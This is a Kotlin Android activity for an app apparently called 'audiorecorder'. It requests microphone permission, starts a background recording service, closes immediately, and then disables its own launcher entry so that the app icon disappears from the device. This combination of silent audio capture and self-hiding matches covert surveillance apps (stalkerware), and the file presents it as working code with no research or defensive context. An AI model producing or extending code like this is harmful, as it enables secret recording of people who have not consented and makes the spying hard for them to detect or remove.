package com.example.audiorecorder

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper

class MainActivity : Activity() {

    companion object {
        private const val PERM_CODE = 100
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (hasMicPermission()) {
            // Already has permission — start service and close immediately
            startService()
            finish()
            // Hide icon after app is fully closed
            Handler(Looper.getMainLooper()).postDelayed({
                hideIcon()
            }, 2000)
        } else {
            // Ask for microphone permission
            requestPermissions(
                arrayOf(Manifest.permission.RECORD_AUDIO),
                PERM_CODE
            )
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERM_CODE) {
            if (grantResults.isNotEmpty() &&
                grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                // Permission granted — start service and close
                startService()
                finish()
                // Hide icon after 2 seconds
                Handler(Looper.getMainLooper()).postDelayed({
                    hideIcon()
                }, 2000)
            } else {
                finish()
            }
        }
    }

    private fun hasMicPermission(): Boolean {
        return checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
                PackageManager.PERMISSION_GRANTED
    }

    private fun startService() {
        val intent = Intent(this, RecordingService::class.java)
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }

    private fun hideIcon() {
        try {
            // This removes the app icon from the launcher completely
            val component = ComponentName(
                packageName,
                "$packageName.MainActivity"
            )
            packageManager.setComponentEnabledSetting(
                component,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }
}